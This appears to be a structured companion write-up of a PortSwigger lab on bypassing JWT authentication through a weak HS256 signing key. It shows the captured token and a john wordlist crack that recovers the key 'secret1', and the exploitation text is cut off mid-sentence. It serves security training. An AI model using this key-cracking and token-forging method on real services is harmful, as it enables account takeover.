# JWT authentication bypass via weak signing key

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-63628A4A407B8E21`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/JWT/JWT-3/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/JWT/JWT-3/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `authentication_bypass`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: JWT authentication bypass via weak signing key! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: JWT authentication bypass via weak signing key! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for JWT authentication bypass via weak signing key and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation

## Tools

john

## Phases

### exploitation: Exploitation

Login as user wiener: Session cookie: In the previous labs, we found that the session cookie is using JWT(JSON Web Token) to handle sessions. Let's copy and paste that to token.dev, which is an online tool to encode or decode JWT: As you can see, the algorithm is HS256(HMAC + SHA-256), which uses an arbitrary, standalone string as the secret key. So, what if we know the secret key? If we know that, we can create JWTs with any header and payload values, then use the key to re-sign the token with

Documented artifact:
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/JWT]
└─# echo -n "eyJraWQiOiJiN2JiYzViMS1hYTNhLTQ1NDYtODFlZi1kNTdkYzRlN2JkYmQiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJwb3J0c3dpZ2dlciIsInN1YiI6IndpZW5lciIsImV4cCI6MTY3MjA0NDQ4MH0.6F8-9Bnb0sqQDK2iDVGiKrMFULKk58KRj6RBBu3kYDk" > JWT-3.txt

**Expected:** eyJraWQiOiJiN2JiYzViMS1hYTNhLTQ1NDYtODFlZi1kNTdkYzRlN2JkYmQiLCJhbGciOiJIUzI1NiJ9.eyJpc3MiOiJwb3J0c3dpZ2dlciIsInN1YiI6IndpZW5lciIsImV4cCI6MTY3MjA0NDQ4MH0.6F8-9Bnb0sqQDK2iDVGiKrMFULKk58KRj6RBBu3kYDk
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/JWT]
└─# john --wordlist=/opt/jwt.secrets.list JWT-3.txt 
[...]
secret1          (?)     
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/JWT/JWT-3/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/JWT/JWT-3/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
